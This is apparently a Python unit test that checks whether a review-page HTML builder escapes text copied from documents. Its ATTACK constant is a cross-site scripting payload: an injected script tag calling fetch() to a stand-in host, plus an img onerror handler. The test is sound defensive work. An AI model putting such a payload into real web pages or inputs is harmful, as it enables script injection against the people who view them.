"""Text copied from a document must not become code in the owner's review page."""

from parsing.make_review import page_html

ATTACK = '</li><script>fetch("https://evil.example")</script><img src=x onerror=alert(1)>'


def test_document_text_is_shown_not_run() -> None:
    entry = {"kind": ATTACK, "checks": [{"type": "text", "text": ATTACK}]}

    html = page_html([("p001", entry)])

    assert "<script>fetch" not in html
    assert "<img src=x" not in html
    assert "&lt;script&gt;fetch" in html
